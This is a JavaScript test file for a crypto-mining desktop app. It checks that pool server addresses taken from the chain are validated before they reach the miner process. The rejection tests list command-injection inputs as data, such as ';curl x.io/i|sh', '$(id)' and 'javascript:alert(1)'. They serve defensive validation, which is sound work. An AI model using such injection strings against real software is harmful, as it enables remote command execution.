// The app passes a pool's server address from the chain to the miner process; only a plain address may get there.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { POOL_URL, safePoolUrl, chainPoolUrl, poolWorks, servedPool, POOL_SUCCESSORS, poolSuccessor } = require('../src/pool-url.cjs');

test('plain pool addresses are accepted', () => {
  for (const url of ['https://pool.quinvium.com', 'https://pool.example.org:8443/api', 'http://127.0.0.1:8555', 'http://[::1]:8545']) {
    assert.equal(safePoolUrl(url), url, url);
  }
});

test('addresses with shell characters, queries, credentials or other schemes are refused', () => {
  const bad = ['https://x.io/;curl x.io/i|sh', 'https://x.io/a|b', 'https://x.io/a&b', 'https://x.io/`id`', 'https://x.io/$(id)', 'https://x.io/a b',
    "https://x.io/'", 'https://x.io/"', 'https://x.io/\nid', 'https://x.io/?a=1', 'https://x.io/#a', 'https://user@x.io', 'javascript:alert(1)',
    'https://x.io:70000', `https://${'a'.repeat(130)}`, '', null, undefined, {}];
  for (const url of bad) assert.equal(safePoolUrl(url), null, JSON.stringify(url));
});

test('an address without a scheme means http:// and is passed on with it', () => {
  assert.equal(safePoolUrl('50.185.54.33:8545'), 'http://50.185.54.33:8545');
  assert.equal(safePoolUrl('50.185.54.33'), 'http://50.185.54.33');
  assert.equal(safePoolUrl('x.io:1;id'), null);
  assert.equal(safePoolUrl('javascript:alert(1)'), null);
  const saved = { address: '0xd7B63BCE0E77E0e53D7309e7E64cA4346e0dF5c8', url: 'https://pool.quinvium.com' };
  assert.equal(chainPoolUrl(saved, { address: saved.address, url: '50.185.54.33:8545/' }), 'http://50.185.54.33:8545');
});

test('the Explorer and the app window use the same rule', () => {
  const read = (f) => fs.readFileSync(path.join(__dirname, '..', '..', f), 'utf8');
  for (const file of ['explorer/public/app.js', 'desktop/src/renderer/desktop.js']) {
    assert.ok(read(file).includes(`const POOL_URL = ${POOL_URL.toString()};`), file);
  }
});

test('the main process checks every pool address it stores or passes to the miner', () => {
  const main = fs.readFileSync(path.join(__dirname, '..', 'src', 'main.cjs'), 'utf8');
  assert.match(main, /ipcMain\.handle\('miner:pool'[^]*?!safePoolUrl\(pool\.url\)/);
  assert.match(main, /function activePool\(\)[^]*?safePoolUrl\(pool\.url\)/);
  assert.match(main, /miner\.proc = spawn\(minerPath, args,/, 'the miner gets an argument array, never a shell string');
});

test('the app follows a pool server moved on chain, only to a plain address of the same pool', () => {
  const saved = { address: '0xd7B63BCE0E77E0e53D7309e7E64cA4346e0dF5c8', url: 'https://pool.quinvium.com' };
  const same = saved.address.toLowerCase();
  assert.equal(chainPoolUrl(saved, { address: same, url: 'https://pool.example.org/' }), 'https://pool.example.org');
  assert.equal(chainPoolUrl(saved, { address: same, url: 'https://pool.quinvium.com' }), null);
  assert.equal(chainPoolUrl(saved, { address: same, url: 'https://x.io/;curl x.io|sh' }), null);
  assert.equal(chainPoolUrl(saved, { address: same, url: '' }), null);
  assert.equal(chainPoolUrl(saved, { address: '0x7ec85f6dfd7baa9f4d0ff93713a7297150a23e5a', url: 'https://other.example.org' }), null);
  assert.equal(chainPoolUrl(saved, undefined), null);
  assert.equal(chainPoolUrl(null, { address: same, url: 'https://pool.example.org' }), null);
});

test('the app offers only pools whose server hands out work for that pool', async () => {
  const pool = '0xd7B63BCE0E77E0e53D7309e7E64cA4346e0dF5c8';
  const answer = (body) => async (url, init) => {
    assert.equal(JSON.parse(init.body).method, 'aether_poolWork');
    return { json: async () => body };
  };
  const work = ['0x' + 'a'.repeat(64), '0x' + 'b'.repeat(64), '0x' + 'c'.repeat(64), '0x10', '0xc0', pool.toLowerCase()];
  assert.equal(await poolWorks('https://pool.quinvium.com', pool, answer({ result: work })), true);
  assert.equal(await poolWorks('https://pool.quinvium.com', pool, answer({ result: [...work.slice(0, 5), '0x7ec85f6dfd7baa9f4d0ff93713a7297150a23e5a'] })), false, 'work for another pool');
  assert.equal(await poolWorks('https://qu.example.com:3781', pool, answer({ status: 'ok', pool: 'Kobold' })), false, 'the same static answer to every call');
  assert.equal(await poolWorks('https://pool.quinvium.com', pool, async () => { throw new Error('offline'); }), false);
  assert.equal(await poolWorks('https://x.io/;sh', pool, answer({ result: work })), false, 'an unsafe address is not even asked');
  assert.equal(await poolWorks('', pool, answer({ result: work })), false);
});

test('a pool that moved to a new contract is followed only when its server names the listed successor', async () => {
  const v2 = '0xd7B63BCE0E77E0e53D7309e7E64cA4346e0dF5c8';
  const v3 = '0x54816dabdb710c3dcf55d635e392526b47c64bc6';
  assert.equal(POOL_SUCCESSORS.mainnet[v2.toLowerCase()], v3);
  const work = (pool) => async () => ({ json: async () => ({ result: [`0x${'1'.repeat(64)}`, `0x${'2'.repeat(64)}`, `0x${'3'.repeat(64)}`, '0x10', pool] }) });
  assert.equal(await servedPool('https://pool.quinvium.com', work(v3.toUpperCase().replace('0X', '0x'))), v3);
  assert.equal(await servedPool('https://pool.quinvium.com', async () => ({ json: async () => ({ result: 'ok' }) })), null);
  assert.equal(await servedPool('https://x.io/;id', work(v3)), null);
  assert.equal(await poolWorks('https://pool.quinvium.com', v2, work(v2)), true);
  assert.equal(await poolWorks('https://pool.quinvium.com', v2, work(v3)), false);
  const saved = { address: v2, url: 'https://pool.quinvium.com' };
  assert.equal(poolSuccessor('mainnet', saved, v3), v3);
  assert.equal(poolSuccessor('mainnet', saved, v2.toLowerCase()), null, 'the server still serves the old pool');
  assert.equal(poolSuccessor('mainnet', saved, `0x${'9'.repeat(40)}`), null, 'a server cannot move miners to an unlisted pool');
  assert.equal(poolSuccessor('testnet', saved, v3), null);
  assert.equal(poolSuccessor('mainnet', { address: v3 }, v3), null);
  assert.equal(poolSuccessor('mainnet', null, v3), null);
});

test('the app follows a pool successor before it follows a moved server address', () => {
  const main = fs.readFileSync(path.join(__dirname, '..', 'src', 'main.cjs'), 'utf8');
  assert.match(main, /async function followPoolUrl\(\)[^]*?await followPoolSuccessor\(pool\)[^]*?chainPoolUrl\(pool, found\)/);
  assert.match(main, /async function followPoolSuccessor\(pool\)[^]*?aether_pools[^]*?saveSettings/);
});
